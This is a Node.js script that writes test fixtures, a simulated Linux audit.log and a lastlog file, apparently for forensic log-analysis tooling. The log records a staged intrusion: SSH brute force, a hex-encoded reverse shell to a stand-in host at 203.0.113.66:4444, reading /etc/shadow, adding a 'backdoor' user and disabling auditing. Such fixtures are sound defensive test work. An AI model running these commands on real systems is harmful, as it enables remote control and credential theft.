// Writes the binary / hex-heavy fixtures: audit.log and lastlog. Usage: node gen-fixtures.cjs <fixturesDir>
const fs = require('fs');
const path = require('path');
const dir = process.argv[2];
const h = (s) => Buffer.from(s).toString('hex').toUpperCase();

const L = [
  `type=DAEMON_START msg=audit(1709280000.000:100): op=start ver=3.0.7 format=raw kernel=5.15.0 auid=4294967295 pid=500 uid=0 ses=4294967295 res=success`,
  `type=USER_AUTH msg=audit(1709287200.100:200): pid=1200 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication grantors=? acct="admin" exe="/usr/sbin/sshd" hostname=198.51.100.23 addr=198.51.100.23 terminal=ssh res=failed'`,
  `type=USER_AUTH msg=audit(1709287201.100:201): pid=1200 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication grantors=? acct="root" exe="/usr/sbin/sshd" hostname=198.51.100.23 addr=198.51.100.23 terminal=ssh res=failed'`,
  `type=USER_LOGIN msg=audit(1709287260.000:210): pid=1300 uid=0 auid=1001 ses=5 msg='op=login id=1001 exe="/usr/sbin/sshd" hostname=? addr=198.51.100.23 terminal=/dev/pts/1 res=success'\x1dUID="root" AUID="deploy" ID="deploy"`,
  `type=SYSCALL msg=audit(1709287300.500:300): arch=c000003e syscall=59 success=yes exit=0 a0=55d0c1a2b3c0 a1=55d0c1a2b400 a2=55d0c1a2b450 a3=0 items=2 ppid=1310 pid=1320 auid=1001 uid=1001 gid=1001 euid=1001 tty=pts1 ses=5 comm="bash" exe="/usr/bin/bash" key="exec_watch"`,
  `type=EXECVE msg=audit(1709287300.500:300): argc=3 a0="bash" a1="-c" a2=${h('bash -i >& /dev/tcp/203.0.113.66/4444 0>&1')}`,
  `type=CWD msg=audit(1709287300.500:300): cwd="/tmp"`,
  `type=PROCTITLE msg=audit(1709287300.500:300): proctitle=${h('bash\0-c\0bash -i')}`,
  `type=USER_CMD msg=audit(1709287400.000:400): pid=1400 uid=1001 auid=1001 ses=5 msg='cwd="/home/deploy" cmd=${h('cat /etc/shadow')} exe="/usr/bin/sudo" terminal=pts/1 res=success'`,
  `type=ADD_USER msg=audit(1709287500.000:500): pid=1500 uid=0 auid=1001 ses=5 msg='op=adding user id=1337 exe="/usr/sbin/useradd" acct="backdoor" res=success'`,
  `type=CONFIG_CHANGE msg=audit(1709287600.000:600): auid=1001 ses=5 op=remove_rule key="exec_watch" list=4 res=1`,
  `type=ANOM_PROMISCUOUS msg=audit(1709287650.000:650): dev=eth0 prom=256 old_prom=0 auid=1001 uid=0 gid=0 ses=5`,
  `node=web1 type=SERVICE_STOP msg=audit(1709287700.000:700): pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=auditd comm="systemd" exe="/usr/lib/systemd/systemd" hostname=? addr=? terminal=? res=success'`,
];
fs.writeFileSync(path.join(dir, 'audit.log'), L.join('\n') + '\n');

// lastlog: uid 0 on tty1, uid 1001 from 198.51.100.23, everything else never logged in.
const S = 292;
const b = Buffer.alloc(S * 1002);
const put = (uid, t, line, host) => { b.writeInt32LE(t, uid * S); b.write(line, uid * S + 4); b.write(host, uid * S + 36); };
put(0, Date.UTC(2024, 2, 1, 9, 20) / 1000, 'tty1', '');
put(1001, Date.UTC(2024, 2, 1, 10, 1) / 1000, 'pts/1', '198.51.100.23');
fs.writeFileSync(path.join(dir, 'lastlog'), b);
